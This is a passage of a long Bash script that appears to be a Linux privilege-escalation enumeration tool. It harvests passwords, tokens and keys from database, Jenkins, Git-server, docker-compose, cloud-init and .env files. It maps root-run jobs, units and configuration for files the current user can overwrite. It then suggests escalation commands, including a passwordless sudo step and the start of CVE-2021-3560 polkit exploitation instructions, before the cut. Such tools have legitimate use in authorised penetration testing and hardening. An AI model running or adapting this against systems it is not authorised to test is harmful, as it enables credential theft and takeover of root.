    for f in /etc/mysql/debian.cnf /etc/mysql/my.cnf /etc/mysql/conf.d/*.cnf /etc/mysql/mysql.conf.d/*.cnf /etc/mysql/mariadb.conf.d/*.cnf /etc/my.cnf; do
        prod_cfg "$f" "MySQL/MariaDB" 'skip-grant-tables|secure_file_priv|plugin_dir|^[[:space:]]*(user|password)[[:space:]]*=' "skip-grant-tables means no logins are checked. user = root for the server, an empty secure_file_priv and a writable plugin_dir let database users read, write and load code as root."
    done
    for f in /etc/samba/smb.conf; do
        prod_cfg "$f" "Samba" '^[[:space:]]*(\[|guest ok|writable|writeable|write list|path|force user|valid users|read only)' "Shares with their paths and who may write. 'force user = root' on a writable share writes as root."
    done
    for f in /etc/vsftpd.conf /etc/vsftpd/vsftpd.conf /etc/proftpd/proftpd.conf; do
        prod_cfg "$f" "FTP server" '^[[:space:]]*(anonymous_enable|write_enable|anon_upload_enable|anon_mkdir_write_enable|local_enable|chroot_local_user|anon_root|local_root)' "Anonymous or local write access and where it lands."
    done
    for f in /var/lib/jenkins/secrets/initialAdminPassword /var/lib/jenkins/credentials.xml /var/lib/jenkins/config.xml /var/jenkins_home/credentials.xml; do
        prod_cfg "$f" "Jenkins" 'password|secret|privateKey|username|passphrase|^[0-9a-f]{32}$|useSecurity|authorizationStrategy' "Jenkins stores credentials encrypted with master.key and hudson.util.Secret in the same home; with both they decrypt offline."
    done
    for f in /etc/gitlab/gitlab.rb /etc/gitlab/gitlab-secrets.json /etc/gitea/app.ini /etc/gogs/app.ini /var/lib/gitea/custom/conf/app.ini; do
        prod_cfg "$f" "Git server" 'password|PASSWD|SECRET_KEY|INTERNAL_TOKEN|JWT_SECRET|smtp_|initial_root|^(PATH|HOST|NAME|USER)[[:space:]]*=' "The git server's database login and signing secrets."
    done
    for f in /etc/crypttab; do
        prod_cfg "$f" "Disk encryption (crypttab)" 'keyscript|/[A-Za-z]' "Key files and keyscripts for encrypted volumes. The same material is packed into the initrd in /boot."
    done
    # compose files: what the containers get from the host
    while IFS= read -r f; do
        prod_cfg "$f" "docker-compose" 'docker\.sock|privileged:|-[[:space:]]*/:/|-[[:space:]]*/(etc|root|home)[:/]|PUID=0|user:[[:space:]]*"?(root|0)|network_mode:[[:space:]]*"?host|pid:[[:space:]]*"?host|cap_add|PASSWORD|SECRET|_KEY|TOKEN' \
            "A container that gets the docker socket, the host root, or 'privileged' is root on the host for whoever controls that container."
    done < <(timeout 10 find /opt /srv /home /var/www /root /etc /usr/local $EXTRA_ROOTS -maxdepth 5 -xdev -type f -readable \
        \( -name 'docker-compose*.yml' -o -name 'docker-compose*.yaml' -o -name 'compose.yml' -o -name 'compose.yaml' \) 2>/dev/null | head -6)
fi

CRED_N=0
CRED_MORE=""
while IFS= read -r envfile; do
    [ -n "$envfile" ] || continue
    case "$PROD_SEEN" in *" $envfile "*) continue ;; esac
    grep -Iq . "$envfile" 2>/dev/null || continue
    case "$envfile" in
        *.py|*.sh|*.pl|*.rb|*.js|*.php|*.bash|*.go|*.java|*.ts|*.erl|*.escript) cre="$CODE_CRED_RE" ;;
        *.*) cre="$CRED_RE" ;;
        *) cre="$CODE_CRED_RE" ;;
    esac
    case "$envfile" in *wp-config*|*config*.php*|*conf*.php|*settings.php|*.env|*.env.*|*/.env*|*.inc) cre="$CRED_RE" ;; esac
    HITS=$(grep -inE "$cre" "$envfile" 2>/dev/null | grep -vEi "$NOISE_RE" | head -4 | cut -c1-180)
    [ -n "$HITS" ] || continue
    if [ "$CRED_N" -ge 12 ]; then
        CRED_MORE="${CRED_MORE}${envfile}
"
        continue
    fi
    CRED_N=$((CRED_N + 1))
    CTX=$(grep -inE "(user(name)?|login|db_?user|db_?name|db_?host|host(name)?|server|account)[\"']?[[:space:]]*([=:]|,|=>)" "$envfile" 2>/dev/null \
        | grep -vEi "$NOISE_RE" | head -4 | cut -c1-150)
    CTX_ACC=$(for lu in $LOGIN_USERS $ME; do grep -qw -- "$lu" "$envfile" 2>/dev/null && printf '%s ' "$lu"; done)
    add_finding HIGH "Credentials in $envfile" "$(echo "$HITS" | sed 's/^/  /')${CTX:+
with, in the same file:
$(printf '%s\n' "$CTX" | sed 's/^/  /')}${CTX_ACC:+
local accounts named in this file: $CTX_ACC}
$(ls -l "$envfile" 2>/dev/null | awk '{print $1, $3":"$4}')
$(reuse_hint)" \
        "cat $envfile"
done <<< "$CRED_FILES"
[ -n "$CRED_MORE" ] && add_finding MED "More files that look like they hold credentials" \
    "$(printf '%s' "$CRED_MORE" | cap_list 15)" "grep -inE 'passw|secret|token|key' $(printf '%s' "$CRED_MORE" | head -1)"

# cloud.cfg ships a NOPASSWD sudo template for its default user. That is only
# a real finding if the user it names actually exists on this box.
if [ -r /etc/cloud/cloud.cfg ] && grep -qE 'NOPASSWD' /etc/cloud/cloud.cfg 2>/dev/null; then
    CI_USER=$(awk '/^[[:space:]]*name:[[:space:]]*/ {print $2; exit}' /etc/cloud/cloud.cfg 2>/dev/null | tr -d '"'"'")
    if [ -n "$CI_USER" ] && id "$CI_USER" >/dev/null 2>&1; then
        CI_SUDO=$(grep -rl "$CI_USER" /etc/sudoers /etc/sudoers.d/ 2>/dev/null | head -1)
        if [ -n "$CI_SUDO" ]; then
            add_finding MED "Cloud-init user '$CI_USER' has passwordless sudo" \
                "Granted via $CI_SUDO — useful if you can become $CI_USER" \
                "su - $CI_USER
sudo -n true && sudo su -"
        fi
    fi
fi

if [ -r /var/lib/cloud/instance/user-data.txt ] && [ -s /var/lib/cloud/instance/user-data.txt ]; then
    add_finding HIGH "Cloud-init user-data is readable" \
        "$(grep -inE "$CRED_RE" /var/lib/cloud/instance/user-data.txt 2>/dev/null | head -5 | sed 's/^/  /')" \
        "cat /var/lib/cloud/instance/user-data.txt"
fi

ps_snap
# =================== WHAT ROOT RUNS, AND WHAT IT TOUCHES ===========
# A root job is only as safe as every file it runs, sources or works on.
# Collect what root executes (level 1), then read the scripts among those
# for the files and directories they use in turn (level 2 and 3), and test
# each path for write access, including replace-by-rename. Read-only.
UNIT_DIRS="/etc/systemd/system /run/systemd/system /usr/lib/systemd/system /usr/local/lib/systemd/system"
[ -L /lib ] || UNIT_DIRS="$UNIT_DIRS /lib/systemd/system"

unit_is_root() {
    local u
    u=$(grep -ihE '^[[:space:]]*User[[:space:]]*=' "$1" 2>/dev/null | tail -1 | cut -d= -f2- | tr -d '[:space:]')
    [ -z "$u" ] || [ "$u" = root ] || [ "$u" = 0 ]
}

# Sources most likely to be custom come first, so they are followed before any cap.
l1_priority() {
    # what root is running right now
    ps_snap
    printf '%s\n' "$PS_SNAPS" | awk '$1=="root" || $1=="0" { $1=""; print }' \
        | grep -vE '^ *\[|gtfo-check|ps -eo|^ *(sudo|su|runuser|setpriv|gosu|sshd:)( |$)' | grep -vF -- "$SELF_NAME" \
        | awk '{ if (length($0) > 300) { $0 = substr($0, 1, 300); sub(/ [^ ]*$/, "") } print }' | sort -u \
        | awk "$ABS_AWK" | awk -F'\t' '{print $1 "\tc\trunning root process:" $2}'

    # commands sudo lets you run
    if [ -n "$SUDO_OUTPUT" ]; then
        printf '%s\n' "$SUDO_OUTPUT" | grep -E '^[[:space:]]+\(' | sed -E 's#(-[A-Za-z]|=)/# /#g' | awk "$ABS_AWK" \
            | awk -F'\t' '{gsub(/^[ \t]+/, "", $2); print $1 "\tc\tsudo rule: " $2}'
    fi
}

# Emits "PATH<TAB>KIND<TAB>SOURCE"; KIND x = executed, c = decide by looks,
# f = configuration file (checked for write access, not followed)
l1_targets() {
    local nonroot f d line
    # systemd units that run as root: Exec* commands and EnvironmentFile
    # shellcheck disable=SC2086
    nonroot=$(grep -rlsiE '^[[:space:]]*User[[:space:]]*=' $UNIT_DIRS 2>/dev/null | while IFS= read -r f; do
        unit_is_root "$f" || printf '%s:\n' "$f"; done)
    # shellcheck disable=SC2086
    grep -rHsiE '^[[:space:]]*(Exec[A-Za-z]+|EnvironmentFile|Path[A-Za-z]+|DirectoryNotEmpty)[[:space:]]*=' $UNIT_DIRS 2>/dev/null \
        | { if [ -n "$nonroot" ]; then grep -vF -- "$nonroot"; else cat; fi; } \
        | awk '{
            i = index($0, ":"); f = substr($0, 1, i - 1); rest = substr($0, i + 1)
            j = index(rest, "="); key = rest; sub(/=.*/, "", key); gsub(/[ \t]/, "", key)
            v = substr(rest, j + 1); gsub(/["\047;=]/, " ", v); n = split(v, a, /[ \t]+/); first = 1
            for (k = 1; k <= n; k++) {
                t = a[k]; sub(/^[-+!@:|]+/, "", t)
                if (t == "") continue
                if (t ~ /^\//) print t "\t" (key ~ /^(Path|Directory)/ ? "c" : (first || key ~ /^Environment/ ? "x" : "c")) "\tsystemd unit " f " (" key ")"
                first = 0
            }
        }'

    # crontabs: every path on every job line
    for f in /etc/crontab /etc/anacrontab /etc/cron.d/* /var/spool/cron/crontabs/* /var/spool/cron/root; do
        [ -f "$f" ] && [ -r "$f" ] || continue
        grep -vE "$CRON_LINE_RE" "$f" 2>/dev/null | awk "$ABS_AWK" \
            | awk -F'\t' -v f="$f" '{print $1 "\tc\tcron job in " f ": " $2}'
    done

    # scripts root runs because of where they are
    for d in /etc/cron.hourly /etc/cron.daily /etc/cron.weekly /etc/cron.monthly /etc/update-motd.d \
        /etc/profile.d /etc/NetworkManager/dispatcher.d /etc/network/if-up.d /etc/network/if-pre-up.d \
        /etc/network/if-down.d /etc/ppp/ip-up.d /etc/init.d; do
        [ -d "$d" ] || continue
        for f in "$d"/*; do
            [ -f "$f" ] && printf '%s\tx\troot runs every file in %s\n' "$f" "$d"
        done
    done
    # configuration root reads: writable = root's behaviour is yours to set
    for d in /etc/apt/apt.conf.d /etc/logrotate.d /etc/pam.d /etc/udev/rules.d /etc/ld.so.conf.d \
        /etc/polkit-1/rules.d /etc/dbus-1/system.d /etc/ssh/sshd_config.d /etc/doas.d /etc/modprobe.d \
        /etc/sysctl.d /etc/security/limits.d /etc/xinetd.d /etc/exports.d; do
        [ -d "$d" ] || continue
        for f in "$d"/*; do
            [ -f "$f" ] && printf '%s\tf\tconfiguration root reads from %s\n' "$f" "$d"
        done
    done
    for f in /etc/rc.local /etc/profile /etc/bash.bashrc /etc/zsh/zshenv /etc/zsh/zshrc /etc/environment \
        /etc/ssh/sshd_config /etc/logrotate.conf /etc/ld.so.conf /etc/ld.so.preload /etc/doas.conf \
        /etc/inittab /etc/exports /etc/fstab /etc/login.defs /etc/security/pam_env.conf /etc/aliases \
        /root/.bashrc /root/.profile /root/.bash_profile /root/.ssh/authorized_keys; do
        fk=f
        case "$f" in /etc/rc.local|/etc/profile|/etc/bash.bashrc|/etc/zsh/*|/root/.bashrc|/root/.profile|/root/.bash_profile) fk=x ;; esac
        { [ -e "$f" ] || [ "$f" = /root/.ssh/authorized_keys ]; } && printf '%s\t%s\tread or run by root (%s)\n' "$f" "$fk" "$f"
    done

    # commands named inside configuration that root acts on
    {
        # logrotate script blocks
        cat /etc/logrotate.conf /etc/logrotate.d/* 2>/dev/null \
            | awk '/^[ \t]*(pre|post)rotate|^[ \t]*(first|last)action|^[ \t]*preremove/ {s=1; next} /endscript/ {s=0} s' \
            | awk "$ABS_AWK" | awk -F'\t' '{print $1 "\tc\tlogrotate script block: " $2}'
        # apt hooks
        grep -hsE 'Invoke|Pre-Install-Pkgs|Post-Install' /etc/apt/apt.conf /etc/apt/apt.conf.d/* 2>/dev/null \
            | awk "$ABS_AWK" | awk -F'\t' '{print $1 "\tc\tapt hook: " $2}'
        # udev RUN programs
        grep -hsE 'RUN(\+|)=|PROGRAM=' /etc/udev/rules.d/* 2>/dev/null \
            | awk "$ABS_AWK" | awk -F'\t' '{print $1 "\tc\tudev rule: " $2}'
        # D-Bus system-activated services
        grep -hsE '^[[:space:]]*Exec[[:space:]]*=' /usr/share/dbus-1/system-services/* /etc/dbus-1/system-services/* \
            /usr/local/share/dbus-1/system-services/* 2>/dev/null \
            | awk "$ABS_AWK" | awk -F'\t' '{print $1 "\tc\tD-Bus system service: " $2}'
        # sshd helper programs
        grep -hsiE '^[[:space:]]*(AuthorizedKeysCommand|AuthorizedPrincipalsCommand|ForceCommand|Subsystem)[[:space:]]' \
            /etc/ssh/sshd_config /etc/ssh/sshd_config.d/* 2>/dev/null \
            | awk "$ABS_AWK" | awk -F'\t' '{print $1 "\tc\tsshd_config: " $2}'
        # PAM helper programs and lists
        grep -hsE 'pam_exec\.so|pam_listfile\.so|pam_script' /etc/pam.d/* 2>/dev/null \
            | awk "$ABS_AWK" | awk -F'\t' '{print $1 "\tc\tPAM: " $2}'
        # inittab / xinetd servers
        grep -hsE 'server[[:space:]]*=' /etc/xinetd.d/* 2>/dev/null \
            | awk "$ABS_AWK" | awk -F'\t' '{print $1 "\tc\txinetd service: " $2}'
        # programs the SNMP daemon runs on request
        grep -hsE '^[[:space:]]*(extend|exec|pass|pass_persist|sh)[[:space:]]' /etc/snmp/snmpd.conf /etc/snmp/snmpd.conf.d/* 2>/dev/null \
            | awk "$ABS_AWK" | awk -F'\t' '{print $1 "\tc\tsnmpd runs this on an SNMP query (as the snmpd account, often root): " $2}'
        # mail alias pipes
        grep -hsE '\|[[:space:]]*"?/' /etc/aliases /etc/mail/aliases /etc/postfix/aliases 2>/dev/null \
            | awk "$ABS_AWK" | awk -F'\t' '{print $1 "\tc\tmail alias pipe (runs as the mail delivery user): " $2}'
        # at jobs, when readable
        cat /var/spool/cron/atjobs/* /var/spool/at/* 2>/dev/null | grep -vE '^[A-Za-z_]+=|^(umask|cd|export)' \
            | awk "$ABS_AWK" | awk -F'\t' '{print $1 "\tc\tat job: " $2}'
    } 2>/dev/null
}

SELF_PATH=$(readlink -f "$0" 2>/dev/null)
SELF_NAME=$(basename "$0")
RX_CRIT=""; RX_HIGH=""; RX_MED=""
CUSTOM_ROOT_SCRIPTS=""; CRS_N=0
RX_SEEN=" "
HANDOVER=" "; HANDOVER_L=""
SCANNED=" "
SCAN_N=0

rx_row() {   # BUCKET PATH REASON SOURCE
    case "$RX_SEEN" in *" $2 "*) return ;; esac
    RX_SEEN="${RX_SEEN}$2 "
    local row="$2
    why:  $3
    used: $(printf '%s' "$4" | cut -c1-220)
"
    case "$1" in
        CRIT) RX_CRIT="${RX_CRIT}${row}" ;;
        HIGH) RX_HIGH="${RX_HIGH}${row}" ;;
        *)    RX_MED="${RX_MED}${row}" ;;
    esac
}

# Does LINE run or source PATH (as opposed to reading or writing it)?
line_runs() {
    local l="$1" p="$2"
    l="${l#"${l%%[![:space:]]*}"}"
    case "$l" in
        "$p"*|*". $p"*|*"source $p"*|*"sh $p"*|*"bash $p"*|*"exec $p"*|*"python $p"*|*"python3 $p"*\
        |*"perl $p"*|*"ruby $p"*|*"php $p"*|*"run-parts"*"$p"*|*"&& $p"*|*"; $p"*|*"| $p"*|*"\"$p\""*) return 0 ;;
    esac
    return 1
}

# A directory a root job uses may be locked while single files in it are not
# (ACLs, a stray chmod). dir_children DIR LINE SOURCE
dir_children() {
    local d="$1" line="$2" src="$3" c n=0 sev
    for c in "$d"/*; do
        [ -e "$c" ] && [ ! -d "$c" ] && [ ! -S "$c" ] && [ -w "$c" ] || continue
        sev=HIGH
        case "$line" in *run-parts*|*' for '*|'for '*|*'. '*|*source*|*'*'*) is_execish "$c" && sev=CRIT ;; esac
        rx_row "$sev" "$c" "file is writable by you, inside a directory this root job uses ($d)" "$src"
        n=$((n + 1)); [ "$n" -ge 10 ] && break
    done
}

# Root running a file that belongs to another account means that account
# is one step from root. nonroot_owner FILE SOURCE KIND
nonroot_owner() {
    local f="$1" o
    [ -O "$f" ] && return
    o=$(stat -c '%U' "$f" 2>/dev/null) || return
    case "$o" in root|"$ME"|UNKNOWN|'') return ;; esac
    { [ "$3" = x ] || is_execish "$f"; } || return
    rx_row MED "$f" "owned by '$o', not by root: whoever controls that account controls what root runs here" "$2"
}

# line_other_user LINE -> prints the account when the line starts its command
# as someone other than root (su user -c, sudo -u, runuser, --chuid ...).
line_other_user() {
    local l u=""
    case "$1" in *su*|*runuser*|*chuid*|*reuid*|*gosu*|*setuidgid*) ;; *) return 1 ;; esac
    l=$(printf '%s' "$1" | sed -E "s/\"[^\"]*\"/ Q /g; s/'[^']*'/ Q /g")
    u=$(printf '%s\n' "$l" | sed -nE 's/.*(sudo|runuser)[^|;&]*[[:space:]](-u|--user)[[:space:]=]*([A-Za-z0-9_.-]+).*/\3/p; s/.*--(chuid|reuid|user)[[:space:]=]+([A-Za-z0-9_.-]+).*/\2/p; s/.*(^|[[:space:];&|\/])(gosu|su-exec|setuidgid)[[:space:]]+([A-Za-z0-9_.-]+).*/\3/p' | head -1)
    if [ -z "$u" ]; then
        u=$(printf '%s\n' "$l" | sed -nE 's/.*(^|[[:space:];&|\/])(su|runuser)[[:space:]]+(.*)/\3/p' | head -1 \
            | sed -E 's/[|;&].*//; s/(^|[[:space:]])-(c|s|g|G|w)[[:space:]]*[^[:space:]]+/ /g; s/(^|[[:space:]])--(command|shell)[[:space:]=]+[^[:space:]]+/ /g; s/(^|[[:space:]])-[A-Za-z-]*//g' \
            | awk '{print $1}')
    fi
    case "$u" in ''|root|0|Q|'$'*) return 1 ;; esac
    printf '%s' "$u"
}

# scan_script FILE SOURCE DEPTH — follow what a root-run script uses
scan_script() {
    local s="$1" src="$2" depth="$3" p line r sz stock=0 ou
    [ "$SCAN_N" -lt 200 ] || return
    case "$SCANNED" in *" $s "*) return ;; esac
    [ "$s" = "$SELF_PATH" ] && return
    [ -f "$s" ] && [ -r "$s" ] || return
    case "$s" in /usr/bin/*|/usr/sbin/*|/bin/*|/sbin/*|/usr/lib/*|/lib/*|/usr/share/*|/usr/libexec/*) return ;; esac
    sz=$(stat -c %s "$s" 2>/dev/null) || return
    [ "$sz" -lt 262144 ] 2>/dev/null || return
    grep -Iq . "$s" 2>/dev/null || return
    SCANNED="${SCANNED}$s "; SCAN_N=$((SCAN_N + 1))
    case "$s" in /etc/*) is_packaged "$s" && stock=1 ;; esac
    if [ "$depth" -eq 1 ] && [ "$CRS_N" -lt 5 ]; then
        case "$src$s" in "sudo rule"*|"doas rule"*|"configuration root reads"*|*/etc/profile*|*/etc/bash.bashrc|*/etc/zsh/*|*/root/.*) ;; *)
            case "$s" in /etc/init.d/*|/etc/cron.daily/*|/etc/cron.weekly/*|/etc/cron.monthly/*|/etc/cron.hourly/*|/etc/profile*|/etc/bash.bashrc|/etc/update-motd.d/*|/etc/network/*|/etc/zsh/*|/etc/ppp/*|/etc/NetworkManager/*) crs_pk=1 ;; *) crs_pk=0 ;; esac
            if [ "$crs_pk" -eq 0 ] || ! is_packaged "$s"; then
                crs=$(grep -nE 'tar .*-[a-zA-Z]*x|unzip|curl |wget |\|[[:space:]]*(ba)?sh|eval |sudo -u|su -|runuser|chmod |chown |rsync |scp |mysql|/tmp/|/var/tmp/|/dev/shm|\*|sleep |\$\(|`|cp |mv |ln |git |docker |find .*-exec|xargs|php |python|perl ' "$s" 2>/dev/null \
                    | grep -vE '^[0-9]+:[[:space:]]*#' | head -7 | cut -c1-150)
                case "$s" in *.conf|*.cnf|*.cfg|*.ini|*.yml|*.yaml|*.json|*.xml|*.toml|*.service) crs="" ;; esac   # a config is not a script
                if [ -n "$crs" ]; then
                    CRS_N=$((CRS_N + 1))
                    CUSTOM_ROOT_SCRIPTS="${CUSTOM_ROOT_SCRIPTS}$s    (run via: $(printf '%s' "$src" | cut -c1-110))
$(printf '%s\n' "$crs" | sed 's/^/  /')
"
                fi
            fi ;;
        esac
    fi
    while IFS=$'\t' read -r p line; do
        [ -n "$p" ] || continue
        case "$p" in
            /dev/*|/proc/*|/sys/*|/usr/bin/*|/usr/sbin/*|/bin/*|/sbin/*|/usr/lib/*|/lib/*|/lib64/*|/usr/share/*|/usr/include/*) continue ;;
            /dev|/proc|/sys|/tmp|/var/tmp|/dev/shm|/etc|/var|/usr|/home|/root|/opt|/srv|/run|/var/log|/var/run|/var/lib) continue ;;
        esac
        [ "$p" = "$s" ] && continue
        case "$p" in *[-_.]) continue ;; esac
        if [ -S "$p" ]; then
            [ -w "$p" ] && SOCKS_EXTRA="${SOCKS_EXTRA}$p
"
            continue
        fi
        line=$(printf '%s' "$line" | sed 's/^[[:space:]]*//' | cut -c1-160)
        # started as another account: not something root runs
        if ou=$(line_other_user "$line"); then
            [ "$ou" = "$ME" ] || [ ! -f "$p" ] || case "$HANDOVER" in *" $p "*) ;; *)
                HANDOVER="${HANDOVER}$p "
                HANDOVER_L="${HANDOVER_L}$p   (root starts it as $ou in $s)
" ;; esac
            continue
        fi
        # a distribution's own script: only what it runs matters, not every file it touches
        if [ "$stock" -eq 1 ] && ! line_runs "$line" "$p"; then
            case "$line" in rm\ *|*' rm '*|*mount*|*mkdir*|*touch*|*'[ -'*|*'test -'*|*'>'*|*chmod*|*chown*) continue ;; esac
            [ -d "$p" ] && continue
        fi
        case "$p" in
            /tmp/*|/var/tmp/*|/dev/shm/*)
                # A fixed name in a world-writable directory: whoever creates it first owns it.
                case "$p$line" in *XXXX*|*mktemp*|*tempfile*|*'$$'*) continue ;; esac
                if [ ! -e "$p" ] || [ -w "$p" ] || [ -O "$p" ]; then
                    if line_runs "$line" "$p"; then
                        rx_row CRIT "$p" "fixed path in a world-writable directory, and root runs it" "$s ($src): $line"
                    else
                        rx_row MED "$p" "fixed path in a world-writable directory (symlink / pre-creation)" "$s ($src): $line"
                    fi
                fi
                continue ;;
        esac
        if r=$(why_writable "$p"); then
            if [ -d "$p" ]; then
                case "$line" in
                    *'*'*|*run-parts*|*' -R '*|*' -r '*|*--recursive*|*rsync*|*'tar '*|*chown*|*chmod*|*' for '*|'for '*)
                        r="$r; this line works on everything in it (wildcard, loop or recursive operation)" ;;
                esac
                rx_row HIGH "$p/" "$r" "$s ($src): $line"
            elif line_runs "$line" "$p" || is_execish "$p"; then
                rx_row CRIT "$p" "$r" "$s ($src): $line"
            else
                rx_row HIGH "$p" "$r" "$s ($src): $line"
            fi
        elif [ -d "$p" ]; then
            case "$line" in *PATH=*) continue ;; esac
            dir_children "$p" "$line" "$s ($src): $line"
        elif [ -f "$p" ]; then
            nonroot_owner "$p" "$s ($src): $line" c
            # follow only what is run or sourced; a file that is merely read is data
            [ "$depth" -lt 3 ] && { line_runs "$line" "$p" || is_execish "$p"; } && scan_script "$p" "used by $s" $((depth + 1))
        fi
    done < <(awk "$ABS_AWK" "$s" 2>/dev/null | head -150)
}

if [ "$IS_ROOT" -eq 0 ]; then
    L1=$( { l1_priority; l1_targets; } 2>/dev/null | awk -F'\t' '!seen[$1]++')
    SOCKS_EXTRA=""
    ALREADY=$(printf '%s\n%s\n%s\n' "$CRON_W" "$SVC_W" "$(printf '%s\n' "$CRON_DIRW" | awk '{print $1}')")
    while IFS=$'\t' read -r p kind src; do
        [ -n "$p" ] || continue
        case "$p" in /dev/*|/proc/*|/sys/*|/dev|/proc|/sys|/|/tmp|/var/tmp) continue ;; esac
        line_other_user "$src" >/dev/null && continue
        # sockets are judged as sockets further down, not as files
        if [ -S "$p" ]; then
            [ -w "$p" ] && SOCKS_EXTRA="${SOCKS_EXTRA}$p
"
            continue
        fi
        if r=$(why_writable "$p"); then
            printf '%s\n' "$ALREADY" | grep -qxF -- "$p" && continue
            if [ -d "$p" ]; then
                case "$src" in
                    *'*'*|*' -R '*|*rsync*|*'tar '*|*chown*|*chmod*)
                        r="$r; the job works on everything in it (wildcard or recursive operation)" ;;
                esac
                rx_row HIGH "$p/" "$r" "$src"
            elif [ "$kind" = x ] || [ "$kind" = f ] || is_execish "$p"; then
                # a whole directory of such files being replaceable is one finding, not twenty
                case "$src$r" in
                    "root runs every file in "*"can be replaced"*|"configuration root reads from "*"can be replaced"*)
                        rx_row CRIT "${p%/*}/*" "${r%%, so *}, so every file in it can be replaced or added" "$src" ;;
                    *)  rx_row CRIT "$p" "$r" "$src" ;;
                esac
            else
                rx_row HIGH "$p" "$r" "$src"
            fi
        fi
    done <<< "$L1"
    # second pass, so that a file root runs directly is reported as such
    # before it can turn up as a side effect of following another script
    while IFS=$'\t' read -r p kind src; do
        [ -n "$p" ] || continue
        case "$p" in /dev/*|/proc/*|/sys/*|/dev|/proc|/sys|/|/tmp|/var/tmp) continue ;; esac
        case "$RX_SEEN" in *" $p "*) continue ;; esac
        line_other_user "$src" >/dev/null && continue
        if [ -d "$p" ]; then
            [ -w "$p" ] || dir_children "$p" "$src" "$src"
        elif [ -f "$p" ] && [ ! -S "$p" ]; then
            nonroot_owner "$p" "$src" "$kind"
            [ "$kind" = f ] || scan_script "$p" "$src" 1
        fi
    done <<< "$L1"

    if [ -n "$RX_CRIT" ]; then
        add_finding CRIT "Files that root runs or loads, and that you can change" \
            "$(printf '%s' "$RX_CRIT" | head -72)
Takes effect the next time the job, service, login or command that uses the file runs." \
            "$(printf '%s' "$RX_CRIT" | grep -v '^    ' | head -4 | sed 's/^/ls -ld /')"
    fi
    if [ -n "$RX_HIGH" ]; then
        add_finding HIGH "Files and directories a root job works on, and that you can change" \
            "$(printf '%s' "$RX_HIGH" | head -72)
Read the job: a file it copies, chowns, archives or parses from here is input you control." \
            "$(printf '%s' "$RX_HIGH" | grep -v '^    ' | head -4 | sed 's/^/ls -ld /')"
    fi
    if [ -n "$RX_MED" ]; then
        add_finding MED "Root-run files owned by other accounts, and fixed /tmp paths used by root" \
            "$(printf '%s' "$RX_MED" | head -45)" ""
    fi

    [ -n "$HANDOVER_L" ] && add_finding INFO "Programs root starts as another account (they run as that account, not as root)" \
        "$(printf '%s' "$HANDOVER_L" | cap_list 6)" ""

    # Drop-in directories of root units: a new *.conf there overrides the unit.
    UNIT_DROPINS=""
    # shellcheck disable=SC2086
    while IFS= read -r d; do
        [ -n "$d" ] || continue
        r=$(why_writable "$d") && UNIT_DROPINS="${UNIT_DROPINS}$d  ($r)
"
    done < <(find $UNIT_DIRS -maxdepth 1 -type d \( -name '*.d' -o -name '*.wants' -o -name '*.requires' \) 2>/dev/null)
    [ -n "$UNIT_DROPINS" ] && add_finding CRIT "Writable systemd drop-in directory" \
        "$(printf '%s' "$UNIT_DROPINS" | cap_list 8)
A .conf file placed here overrides settings of the unit it belongs to." \
        "systemctl cat $(basename "$(printf '%s' "$UNIT_DROPINS" | head -1 | awk '{print $1}')" .d) 2>/dev/null"

    # Directories whose contents root reads as configuration or runs.
    CFG_DIRS_W=""
    for d in /etc/apt/apt.conf.d /etc/logrotate.d /etc/pam.d /etc/polkit-1/rules.d /etc/polkit-1/localauthority \
        /etc/dbus-1/system.d /etc/dbus-1/system-services /usr/share/dbus-1/system-services /etc/udev/rules.d \
        /etc/ssh /etc/ssh/sshd_config.d /etc/update-motd.d /etc/NetworkManager/dispatcher.d /etc/network/if-up.d \
        /etc/default /etc/security /etc/cron.weekly /etc/cron.monthly /etc/exports.d /etc/modprobe.d \
        /etc/sysctl.d /etc/environment.d /etc/xinetd.d /etc/doas.d /etc/bash_completion.d /etc/rc.d \
        /usr/local/bin /usr/local/sbin /usr/local/lib /usr/lib/systemd/system /usr/share/polkit-1/rules.d \
        /usr/share/polkit-1/actions /etc/systemd /etc/systemd/user /etc/skel /root /root/.ssh; do
        [ -d "$d" ] || continue
        r=$(why_writable "$d") && CFG_DIRS_W="${CFG_DIRS_W}$d  ($r)
"
    done
    [ -n "$CFG_DIRS_W" ] && add_finding HIGH "Writable directories that root reads configuration or programs from" \
        "$(printf '%s' "$CFG_DIRS_W" | cap_list 12)
Root picks up whatever is placed here: config drop-ins, hooks, or programs found through its PATH." \
        "ls -ld $(printf '%s' "$CFG_DIRS_W" | head -3 | awk '{printf "%s ", $1}')"
fi


# ============ POLKIT: decided from the installed package ============
# A version string says little (fixes are backported); the package changelog
# says whether this build has the fix. Only a build without it is reported.
check_polkit() {
    [ "$IS_ROOT" -eq 1 ] && return 0
    local pkg="" full="" up="" vuln3560=0 vuln4034=0 acct="" pk
    case "$PKG_MGR" in
        rpm)  pkg=polkit; full=$(rpm -q --qf '%{VERSION}-%{RELEASE}' polkit 2>/dev/null) || full="" ;;
        dpkg) for pk in policykit-1 polkitd; do
                  full=$(dpkg-query -W -f '${Version}' "$pk" 2>/dev/null) && [ -n "$full" ] && { pkg=$pk; break; }
              done ;;
        *)    return 0 ;;
    esac
    [ -n "$pkg" ] && [ -n "$full" ] || return 0
    case "$full" in *"not installed"*) return 0 ;; esac
    up=$(printf '%s' "$full" | sed -E 's/^[0-9]+://; s/-.*//')
    # CVE-2021-3560: upstream 0.113 to 0.118, and Debian/Ubuntu builds from 0.105-26 on
    if ! pkg_fixed "$pkg" CVE-2021-3560; then
        if ! ver_lt "$up" "0.113" && ver_lt "$up" "0.119"; then vuln3560=1; fi
        if [ "$PKG_MGR" = dpkg ] && [ "$up" = "0.105" ] && dpkg --compare-versions "$full" ge 0.105-26 2>/dev/null; then vuln3560=1; fi
    fi
    # CVE-2021-4034 (PwnKit): every pkexec before 0.120 without the patch
    if [ -u /usr/bin/pkexec ] && ver_lt "$up" "0.120" && ! pkg_fixed "$pkg" CVE-2021-4034; then vuln4034=1; fi

    if [ "$vuln3560" -eq 1 ]; then
        for acct in /usr/libexec/accounts-daemon /usr/lib/accountsservice/accounts-daemon /usr/libexec/accountsservice/accounts-daemon ""; do
            [ -n "$acct" ] && [ -x "$acct" ] && break
        done
        if [ -n "$acct" ] && command -v dbus-send >/dev/null 2>&1; then
            add_finding CRIT "polkit $full has no fix for CVE-2021-3560 (any user can create an admin account)" \
                "package $pkg $full: its changelog does not mention CVE-2021-3560
accounts-daemon ($acct) and dbus-send are present, which is all it needs
polkit asks who is calling after the caller has gone, gets an error, and treats that as root.
Killing dbus-send part-way through the request triggers it; the timing takes a few tries." \
                "# 1. see how long one call takes (the 'real' time), the kill must land about half-way
